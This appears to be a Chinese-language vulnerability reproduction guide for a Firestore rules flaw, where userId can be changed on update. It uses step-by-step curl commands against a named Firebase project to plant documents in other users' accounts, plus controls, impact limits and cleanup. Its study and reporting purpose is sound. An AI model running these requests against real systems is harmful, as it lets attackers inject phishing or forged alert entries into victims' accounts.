# Firestore「create 有校验、update 不校验 userId 不可变」→ 跨用户文档注入

## 0. 模式识别（跨项目通用）

Firestore 规则常见写法，只锁创建不锁更新：

```
match /watchlists/{docId} {
  allow create: if request.auth != null && request.resource.data.userId == request.auth.uid;
  allow update: if request.auth != null && resource.data.userId == request.auth.uid;  // ← 只校验旧值
}
```

漏洞点：update 分支没有断言 `request.resource.data.userId == resource.data.userId`（即字段不可变）。
攻击者可以：用自己的 uid 建文档 → PATCH 把 userId 改成别人 → 文档「移交」进对方账号。

客户端又正好按 `where("userId","==",myUid)` 查询自己的列表，因此新文档会出现在受害者 UI 里。

## 1. 前置条件

1. 一个有效 Firebase ID token（任意登录用户）。
   - 本项目：SIWE 登录，任意自有钱包即可换 custom token → idToken。
2. 受害者的 Firebase uid。
   - 本项目：`visibility=public` 的 watchlists 文档可匿名读，`userId` 字段明文返回。
3. 必须直连 `firestore.googleapis.com`：`curl --noproxy '*'`，python 用
   `urllib.request.build_opener(urllib.request.ProxyHandler({}))` / `requests(trust_env=False)`。
   走本地代理会拿到改写后的/伪造的 200，是本类目标最常见的误判来源。
4. projectId / 集合名从目标前端 bundle 的 firebaseConfig 与代码里现取，不要硬编码。

## 2. 四步复现（以 watchlists 为例）

变量：`PID=dex-screener-16543`；`A` = 攻击者 uid，`B` = 受害者 uid；
`DOCID` = 自选文档 ID（自命名即可）；`TA` = A 的 idToken；`TB` = B 的 idToken。

### 2.1 基线：用自己 uid 创建文档（应 200）

```bash
curl -sS --noproxy '*' -X POST \
 "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/watchlists?documentId=$DOCID" \
 -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
 -d '{"fields":{"userId":{"stringValue":"'$A'"},
               "name":{"stringValue":"probe-doc"},
               "visibility":{"stringValue":"private"},
               "schemaVersion":{"stringValue":"1.0.0"},
               "pairs":{"arrayValue":{}}}}'
# 期望 200，回显 fields.userId = A
```

### 2.2 关键缺陷：updateMask 只改 userId，把它换成受害者（应 200）

```bash
curl -sS --noproxy '*' -X PATCH \
 "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/watchlists/$DOCID?updateMask.fieldPaths=userId" \
 -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
 -d '{"fields":{"userId":{"stringValue":"'$B'"}}}'
# 期望 200，回显 fields.userId 已变成 B
```

> 必须带 `updateMask.fieldPaths=userId`。不带 mask 走全量替换，很多规则会因字段缺失/类型不符拒掉，且不符合「只改一个字段」的最小证明。

### 2.3 受害者视角确认：注入文档出现在「我的列表」（应 200 且命中）

App 拉取自己的列表用的就是这条查询：

```bash
curl -sS --noproxy '*' -X POST \
 "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents:runQuery" \
 -H "Authorization: Bearer $TB" -H 'Content-Type: application/json' \
 -d '{"structuredQuery":{"from":[{"collectionId":"watchlists"}],
      "where":{"fieldFilter":{"field":{"fieldPath":"userId"},"op":"EQUAL",
               "value":{"stringValue":"'$B'"}}},"limit":20}}'
# 期望 200，响应数组含 DOCID
```

### 2.4 证明「所有权真的转移」而非仅字面写入（应 403）

```bash
curl -sS --noproxy '*' \
 "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/watchlists/$DOCID" \
 -H "Authorization: Bearer $TA"
# 期望 403 {"error":{"code":403,"message":"Missing or insufficient permissions."}}
# 原主已失去访问 = update 真的改了权威字段
```

### 2.5 同规则模式扫其他集合

把 `watchlists` 换成 `alerts`、`notificationSettings`（以及其他带 `userId` 归属字段的集合）重复 2.1–2.4：
create 200 → PATCH userId 200 → 受害者 runQuery 可见。本项目三个集合全部成立。

## 3. 判据

成立需同时满足：

- create 用自己 uid → 200；
- PATCH updateMask=userId 改成他人 → 200 且回显新值；
- 受害者 token 的 runQuery 结果里出现该文档（业务等价：受害者「我的自选/告警/通知设置」被注入）；
- 原写者 GET 该文档变 403（证明字段变更生效）。

## 4. 阴性对照（避免误判）

| 对照 | 期望 | 含义 |
|---|---|---|
| B GET A 的私有文档 | 403 | 跨用户读被拒，缺陷不是「规则全开」 |
| A 创建时直接 `userId=B` | 403 | create 侧有 userId==auth.uid 校验 |
| 匿名 GET 该文档 | 403 | 必须持 token 才能打 |

只看到「创建时写 userId=B 被 403」就下结论「不可注入」是错误的——必须走 create-own + update-hijack 两段式。

## 5. 失败常见原因

- **走代理**：返回代理页/200 假象 → 一律 `--noproxy '*'`。
- **缺 updateMask**：全量 PATCH 被规则按字段完整性拒掉。
- **uid 拿错**：Firebase uid ≠ 钱包地址 ≠ 昵称；从文档 userId 字段或 idToken 的 `sub` 取。
- **App Check**：项目开了 App Check 时所有 Firestore 请求 403，需另加 `X-Firebase-AppCheck`（本目标未启用）。
- **集合名不存在**：从 bundle 里 grep `collection(db,"<name>")` 或 `userId` 附近的集合路径。

## 6. 影响边界（如实）

- 可：向任意已知 uid 的账号列表注入自建文档（内容注入/钓鱼条目/伪造告警），三个集合均可。
- 不可：读、改、删他人已有文档（403）；无保密性影响。
- 未验证：服务端通知链路是否按被注入的 `notificationSettings` 实际发信。别把「可能发信」写成结论。

## 7. 清理

测完用原 token 把文档删掉（此时已是 B 所有，需用 B 或管理端清理）：

```bash
curl -sS --noproxy '*' -X DELETE \
 "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/watchlists/$DOCID" \
 -H "Authorization: Bearer $TB"
```